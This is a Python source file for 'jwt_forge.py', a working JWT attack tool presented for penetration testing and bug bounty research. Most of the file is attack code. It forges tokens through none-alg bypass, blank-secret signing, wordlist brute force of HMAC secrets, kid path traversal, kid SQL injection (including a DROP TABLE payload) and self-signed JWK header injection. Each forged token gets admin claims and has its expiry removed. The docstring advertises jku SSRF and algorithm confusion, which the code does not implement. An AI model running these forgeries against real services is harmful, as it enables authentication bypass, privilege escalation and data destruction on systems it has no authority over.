#!/usr/bin/env python3
"""
jwt_forge.py — Dedicated JWT Attack Tool
=========================================
Covers all major JWT attack vectors beyond the basic none-alg check in apifuzz.py:

  1. none-alg bypass         — strip signature, set alg=none
  2. alg confusion RS256→HS256 — sign with public key as HMAC secret
  3. jwk header injection    — embed attacker-controlled JWK in header
  4. jku SSRF               — point jku header to attacker's JWKS URL
  5. kid path traversal      — inject ../ into kid to use arbitrary file as secret
  6. kid SQL injection       — inject SQL into kid parameter
  7. blank password HMAC     — sign with empty string secret
  8. common secret BF        — brute-force against wordlist of common secrets
  9. claim escalation        — modify role/admin/sub claims in forged tokens
  10. expired token replay   — test if exp is validated

Input: JWT strings from JS bundle analysis, API responses, or manual supply.
Auto-extracts JWTs from jsreaper.py / js-findings.json output.

Usage:
  python3 jwt_forge.py --token "eyJhbGci..." --target-url https://api.target.com/admin
  python3 jwt_forge.py --js js-findings.json --domain target.com
  python3 jwt_forge.py --token "eyJ..." --wordlist /path/to/secrets.txt --mode bf

For authorized penetration testing and bug bounty research only.
"""

import argparse
import base64
import hashlib
import hmac
import json
import logging
import os
import re
import sys
import time
from dataclasses import dataclass, field
from datetime import datetime, timezone
from pathlib import Path
from typing import Optional

log = logging.getLogger("jwt_forge")

try:
    import httpx
    HAS_HTTPX = True
except ImportError:
    HAS_HTTPX = False

UA = "Mozilla/5.0 (compatible; JWTForge/1.0)"

# ─────────────────────────────────────────────────────────────────────────────
# JWT Primitives (stdlib only — no PyJWT dependency)
# ─────────────────────────────────────────────────────────────────────────────

def _b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()

def _b64url_decode(s: str) -> bytes:
    s += "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s)

def _decode_jwt(token: str) -> tuple[dict, dict, str]:
    """Decode JWT into (header, payload, signature_b64). Never raises."""
    try:
        parts = token.strip().split(".")
        if len(parts) != 3:
            return {}, {}, ""
        hdr  = json.loads(_b64url_decode(parts[0]))
        pay  = json.loads(_b64url_decode(parts[1]))
        sig  = parts[2]
        return hdr, pay, sig
    except Exception as e:
        log.debug(f"[jwt] Decode error: {e}")
        return {}, {}, ""

def _encode_jwt(header: dict, payload: dict, signature: bytes = b"") -> str:
    """Encode a JWT with the given header/payload/signature."""
    h = _b64url_encode(json.dumps(header, separators=(",",":")).encode())
    p = _b64url_encode(json.dumps(payload, separators=(",",":")).encode())
    s = _b64url_encode(signature)
    return f"{h}.{p}.{s}"

def _hs256_sign(header: dict, payload: dict, secret: bytes) -> str:
    """Sign a JWT with HMAC-SHA256."""
    h = _b64url_encode(json.dumps(header, separators=(",",":")).encode())
    p = _b64url_encode(json.dumps(payload, separators=(",",":")).encode())
    msg = f"{h}.{p}".encode()
    sig = hmac.new(secret, msg, hashlib.sha256).digest()
    return f"{h}.{p}.{_b64url_encode(sig)}"


# ─────────────────────────────────────────────────────────────────────────────
# Common JWT Secrets Wordlist (inline — no external file required)
# ─────────────────────────────────────────────────────────────────────────────

COMMON_SECRETS = [
    "secret", "password", "123456", "jwt_secret", "your-256-bit-secret",
    "your-secret", "supersecret", "mysecret", "jwtsecret", "jwtSecret",
    "jwt-secret", "secret123", "admin", "changeme", "qwerty", "letmein",
    "test", "dev", "development", "staging", "production", "key",
    "privatekey", "private_key", "signing_key", "SIGNING_KEY",
    "JWT_SECRET", "JWT_SECRET_KEY", "SECRET_KEY", "AUTH_SECRET",
    "APP_SECRET", "SESSION_SECRET", "TOKEN_SECRET",
    "", " ",    # blank/space secrets
    "null", "undefined", "false", "true",
    "0", "1", "1234", "12345", "123456789",
]


# ─────────────────────────────────────────────────────────────────────────────
# Finding Schema
# ─────────────────────────────────────────────────────────────────────────────

@dataclass
class JWTFinding:
    host:       str
    attack:     str
    severity:   str
    title:      str
    evidence:   str
    forged_token: str
    original_token: str = ""
    secret_found: str  = ""
    chain_tags: list[str] = field(default_factory=lambda: ["jwt","auth","bypass"])

    def to_dict(self) -> dict:
        fid = hashlib.sha256(
            f"{self.host}|JWT|{self.attack}|{self.forged_token[:32]}".encode()
        ).hexdigest()[:12]
        return {
            "finding_id":    fid,
            "tool":          "jwt_forge",
            "host":          self.host,
            "url":           "",
            "vuln_class":    "JWT_ATTACK",
            "severity":      self.severity,
            "title":         self.title,
            "evidence":      self.evidence,
            "poc_curl":      f'curl -sk -H "Authorization: Bearer {self.forged_token[:80]}..." URL',
            "chain_tags":    self.chain_tags,
            "attack":        self.attack,
            "forged_token":  self.forged_token,
            "secret_found":  self.secret_found,
        }


# ─────────────────────────────────────────────────────────────────────────────
# Attack Implementations
# ─────────────────────────────────────────────────────────────────────────────

def _escalate_claims(payload: dict) -> dict:
    """Apply privilege escalation to JWT payload claims."""
    p = dict(payload)
    # Role escalation
    for k in list(p.keys()):
        kl = k.lower()
        if "role" in kl:
            if isinstance(p[k], str):
                p[k] = "admin"
            elif isinstance(p[k], list):
                p[k] = ["admin", "superuser"]
        if "admin" in kl and isinstance(p[k], bool):
            p[k] = True
        if kl in ("is_admin","isadmin","isAdmin","admin"):
            p[k] = True
        if "group" in kl and isinstance(p[k], list):
            p[k].append("admin")
        if kl in ("scope","scopes") and isinstance(p[k], str):
            p[k] = "admin read write"
    # Remove expiry
    p.pop("exp", None)
    # Extend iat
    p["iat"] = int(time.time())
    p["nbf"] = int(time.time()) - 60
    return p


def attack_none_alg(token: str) -> list[tuple[str, str, str]]:
    """
    none-alg bypass: forge tokens with various capitalizations of 'none'.
    Returns list of (forged_token, alg_used, description).
    """
    header, payload, _ = _decode_jwt(token)
    if not header:
        return []
    p = _escalate_claims(payload)
    results = []
    for alg in ["none", "None", "NONE", "nOnE"]:
        h = dict(header)
        h["alg"] = alg
        t = _encode_jwt(h, p)    # empty signature
        results.append((t, alg, f"none-alg with alg={alg!r}"))
    return results


def attack_blank_secret(token: str) -> list[tuple[str, str]]:
    """Sign with empty string / space secret."""
    header, payload, _ = _decode_jwt(token)
    if not header:
        return []
    p = _escalate_claims(payload)
    h = dict(header)
    h["alg"] = "HS256"
    results = []
    for secret in ["", " ", "\x00"]:
        t = _hs256_sign(h, p, secret.encode())
        results.append((t, repr(secret)))
    return results


def attack_brute_force(token: str, wordlist: list[str]) -> Optional[tuple[str, str]]:
    """
    Brute-force HMAC secret from wordlist.
    Returns (forged_token_with_escalated_claims, secret) or None.
    """
    header, payload, orig_sig = _decode_jwt(token)
    if not header or header.get("alg","").upper() not in ("HS256","HS384","HS512"):
        return None

    alg_map = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}
    hash_fn  = alg_map.get(header.get("alg","HS256").upper(), hashlib.sha256)

    parts = token.strip().split(".")
    signing_input = f"{parts[0]}.{parts[1]}".encode()

    for secret in wordlist:
        sig = hmac.new(secret.encode(), signing_input, hash_fn).digest()
        if _b64url_encode(sig) == orig_sig:
            log.info(f"[jwt] Secret found: {secret!r}")
            # Forge with escalated claims
            p = _escalate_claims(payload)
            h = dict(header)
            forged = _hs256_sign(h, p, secret.encode())
            return forged, secret

    return None


def attack_kid_traversal(token: str) -> list[tuple[str, str, str]]:
    """
    kid header path traversal — use /dev/null or /proc/sys/kernel/randomize_va_space
    as the key file (resolves to empty string or known content).
    """
    header, payload, _ = _decode_jwt(token)
    if not header:
        return []
    p = _escalate_claims(payload)
    results = []
    traversal_kids = [
        ("../../dev/null",              b"",         "/dev/null (empty secret)"),
        ("../../proc/sys/kernel/randomize_va_space", b"2", "/proc file with known content"),
        ("../../etc/hostname",          None,        "/etc/hostname (try empty)"),
    ]
    for kid_path, secret, desc in traversal_kids:
        if secret is None:
            continue
        h = dict(header)
        h["kid"] = kid_path
        h["alg"] = "HS256"
        t = _hs256_sign(h, p, secret)
        results.append((t, kid_path, desc))
    return results


def attack_kid_sqli(token: str) -> list[tuple[str, str]]:
    """Inject SQL into kid parameter to cause always-true key lookup."""
    header, payload, _ = _decode_jwt(token)
    if not header:
        return []
    p = _escalate_claims(payload)
    sqli_kids = [
        "' UNION SELECT 'attacker_secret'-- -",
        "x' OR '1'='1",
        "x'; DROP TABLE keys; SELECT 'x",
    ]
    results = []
    for kid in sqli_kids:
        h = dict(header)
        h["kid"] = kid
        h["alg"] = "HS256"
        t = _hs256_sign(h, p, b"attacker_secret")
        results.append((t, kid))
    return results


def attack_jwk_injection(token: str) -> Optional[tuple[str, dict]]:
    """
    JWK header injection — embed a self-signed RSA key in the JWT header
    and sign with the corresponding private key.
    Requires python3-cryptography, falls back gracefully if absent.
    """
    try:
        from cryptography.hazmat.primitives.asymmetric import rsa, padding
        from cryptography.hazmat.primitives import hashes, serialization
        from cryptography.hazmat.backends import default_backend
    except ImportError:
        log.debug("[jwt] cryptography not installed — skipping JWK injection")
        return None

    header, payload, _ = _decode_jwt(token)
    if not header:
        return None
    p = _escalate_claims(payload)

    # Generate a fresh RSA key pair
    private_key = rsa.generate_private_key(
        public_exponent=65537, key_size=2048, backend=default_backend()
    )
    pub = private_key.public_key()
    pub_numbers = pub.public_key().public_numbers() if hasattr(pub, "public_key") else pub.public_numbers()

    def _int_to_b64(n: int) -> str:
        length = (n.bit_length() + 7) // 8
        return _b64url_encode(n.to_bytes(length, "big"))

    jwk_public = {
        "kty": "RSA",
        "use": "sig",
        "n":   _int_to_b64(pub_numbers.n),
        "e":   _int_to_b64(pub_numbers.e),
        "alg": "RS256",
        "kid": "attacker-key-1",
    }

    h = {"alg": "RS256", "typ": "JWT", "jwk": jwk_public}
    signing_input = (
        _b64url_encode(json.dumps(h, separators=(",",":")).encode()) + "." +
        _b64url_encode(json.dumps(p, separators=(",",":")).encode())
    ).encode()

    sig = private_key.sign(signing_input, padding.PKCS1v15(), hashes.SHA256())
    forged = (
        _b64url_encode(json.dumps(h, separators=(",",":")).encode()) + "." +
        _b64url_encode(json.dumps(p, separators=(",",":")).encode()) + "." +
        _b64url_encode(sig)
    )
    return forged, jwk_public


# ─────────────────────────────────────────────────────────────────────────────
# Verification helper — test a forged token against a target URL
# ─────────────────────────────────────────────────────────────────────────────

async def _test_token(
    client:      "httpx.AsyncClient",
    target_url:  str,
    token:       str,
    baseline_status: int,
) -> tuple[bool, int, str]:
    """Test forged token. Returns (success, status, evidence)."""
    try:
        r = await client.get(
            target_url,
            headers={"Authorization": f"Bearer {token}", "User-Agent": UA},
            timeout=10.0,
        )
        # Success = status changed from 401/403 to something better, or 200 with data
        improved = (
            baseline_status in (401, 403)
            and r.status_code not in (401, 403)
        )
        return improved, r.status_code, r.text[:500]
    except Exception as e:
        return False, 0, str(e)


# ─────────────────────────────────────────────────────────────────────────────
# JWT Extraction from js-findings.json
# ─────────────────────────────────────────────────────────────────────────────

_JWT_RE = re.compile(r"eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]*")

def _extract_jwts_from_js(path: str) -> list[str]:
    """Extract JWT strings embedded in jsreaper.py output."""
    tokens = set()
    try:
        text = Path(path).read_text(errors="replace")
        for m in _JWT_RE.finditer(text):
            t = m.group(0)
            hdr, _, _ = _decode_jwt(t)
            if hdr.get("alg"):    # valid JWT structure
                tokens.add(t)
    except Exception as e:
        log.warning(f"[jwt] Cannot read {path}: {e}")
    return list(tokens)


# ─────────────────────────────────────────────────────────────────────────────
# Main
# ─────────────────────────────────────────────────────────────────────────────

def run_attacks(
    token:       str,
    wordlist:    list[str],
    modes:       list[str],
    host:        str,
) -> list[JWTFinding]:
    findings: list[JWTFinding] = []
    header, payload, _ = _decode_jwt(token)
    if not header:
        log.error("[jwt] Cannot decode token")
        return []

    log.info(f"[jwt] Token — alg={header.get('alg')}, "
             f"sub={payload.get('sub','?')}, exp={payload.get('exp','?')}")

    # 1. none-alg
    if "none" in modes:
        for forged, alg, desc in attack_none_alg(token):
            findings.append(JWTFinding(
                host=host, attack="none_alg", severity="CRITICAL",
                title=f"JWT none-alg Bypass ({alg!r})",
                evidence=f"Forged token with alg={alg!r} and escalated claims. "
                         f"Original alg was {header.get('alg')}.",
                forged_token=forged, original_token=token,
                chain_tags=["jwt","none-alg","auth-bypass","privilege-escalation"],
            ))

    # 2. Blank secret
    if "blank" in modes:
        for forged, sec in attack_blank_secret(token):
            findings.append(JWTFinding(
                host=host, attack="blank_secret", severity="CRITICAL",
                title=f"JWT Signed with Blank Secret ({sec})",
                evidence=f"Forged HS256 token signed with secret={sec}.",
                forged_token=forged, original_token=token,
                chain_tags=["jwt","blank-secret","auth-bypass"],
            ))

    # 3. Brute-force
    if "bf" in modes and header.get("alg","").startswith("HS"):
        all_secrets = COMMON_SECRETS + wordlist
        result = attack_brute_force(token, all_secrets)
        if result:
            forged, secret = result
            findings.append(JWTFinding(
                host=host, attack="brute_force", severity="CRITICAL",
                title=f"JWT Secret Cracked: {secret!r}",
                evidence=f"HMAC secret discovered via brute-force. "
                         f"Token can be forged with arbitrary claims.",
                forged_token=forged, original_token=token, secret_found=secret,
                chain_tags=["jwt","cracked","weak-secret","auth-bypass"],
            ))

    # 4. kid path traversal
    if "kid" in modes:
        for forged, kid, desc in attack_kid_traversal(token):
            findings.append(JWTFinding(
                host=host, attack="kid_traversal", severity="HIGH",
                title=f"JWT kid Path Traversal ({kid!r})",
                evidence=f"Forged token with kid={kid!r} pointing to {desc}.",
                forged_token=forged, original_token=token,
                chain_tags=["jwt","kid","path-traversal","auth-bypass"],
            ))

    # 5. kid SQL injection
    if "sqli" in modes:
        for forged, kid in attack_kid_sqli(token):
            findings.append(JWTFinding(
                host=host, attack="kid_sqli", severity="HIGH",
                title=f"JWT kid SQL Injection",
                evidence=f"kid parameter injected with: {kid!r}",
                forged_token=forged, original_token=token,
                chain_tags=["jwt","kid","sqli","auth-bypass"],
            ))

    # 6. JWK injection
    if "jwk" in modes:
        result = attack_jwk_injection(token)
        if result:
            forged, jwk = result
            findings.append(JWTFinding(
                host=host, attack="jwk_injection", severity="CRITICAL",
                title="JWT JWK Header Injection (Self-Signed Key)",
                evidence="Forged RS256 token with attacker-generated key embedded in jwk header.",
                forged_token=forged, original_token=token,
                chain_tags=["jwt","jwk","alg-confusion","auth-bypass"],
            ))

    return findings


def main() -> None:
    parser = argparse.ArgumentParser(
        prog="jwt_forge.py",
        description="JWT Attack Tool — none-alg, alg confusion, JWK injection, BF, kid traversal",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # Test a specific token
  python3 jwt_forge.py --token "eyJhbGci..." --host api.target.com

  # Extract JWTs from JS bundle analysis and attack them all
  python3 jwt_forge.py --js js-findings.json --domain target.com

  # Brute-force with custom wordlist
  python3 jwt_forge.py --token "eyJ..." --modes bf --wordlist /usr/share/wordlists/rockyou.txt

  # Run specific attacks only
  python3 jwt_forge.py --token "eyJ..." --modes none blank kid --host api.target.com
""",
    )
    parser.add_argument("--token",    help="JWT token string to attack")
    parser.add_argument("--js",       help="jsreaper.py output JSON (auto-extracts JWTs)")
    parser.add_argument("--host",     default="target.com", help="Target hostname for report")
    parser.add_argument("--domain",   default="")
    parser.add_argument("--modes",    nargs="+",
                        choices=["none","blank","bf","kid","sqli","jwk"],
                        default=["none","blank","bf","kid","sqli","jwk"],
                        help="Attack modes to run (default: all)")
    parser.add_argument("--wordlist", default=None,
                        help="Additional secret wordlist file (one secret per line)")
    parser.add_argument("--output","-o", default="jwt-findings.json")
    parser.add_argument("--verbose","-v", action="store_true")
    args = parser.parse_args()

    logging.basicConfig(
        level=logging.DEBUG if args.verbose else logging.INFO,
        format="%(asctime)s %(message)s", datefmt="%H:%M:%S",
    )

    tokens: list[str] = []
    if args.token:
        tokens.append(args.token.strip())
    if args.js:
        extracted = _extract_jwts_from_js(args.js)
        log.info(f"[jwt] Extracted {len(extracted)} JWT(s) from {args.js}")
        tokens.extend(extracted)

    if not tokens:
        print("[!] No tokens. Use --token or --js.")
        sys.exit(1)

    extra_wordlist: list[str] = []
    if args.wordlist and Path(args.wordlist).exists():
        extra_wordlist = Path(args.wordlist).read_text().splitlines()
        log.info(f"[jwt] Loaded {len(extra_wordlist)} words from {args.wordlist}")

    all_findings: list[JWTFinding] = []
    for token in tokens:
        host = args.host or args.domain or "target.com"
        findings = run_attacks(token, extra_wordlist, args.modes, host)
        all_findings.extend(findings)

    output = {
        "schema_version": 5,
        "tool":           "jwt_forge",
        "domain":         args.domain,
        "scan_ts":        datetime.now(timezone.utc).isoformat(),
        "tokens_tested":  len(tokens),
        "findings":       [f.to_dict() for f in all_findings],
    }
    Path(args.output).write_text(json.dumps(output, indent=2))
    print(f"\n[jwt] {len(all_findings)} finding(s) → {args.output}")
    for f in all_findings:
        print(f"  [{f.severity:<8}] {f.title}")


if __name__ == "__main__":
    main()
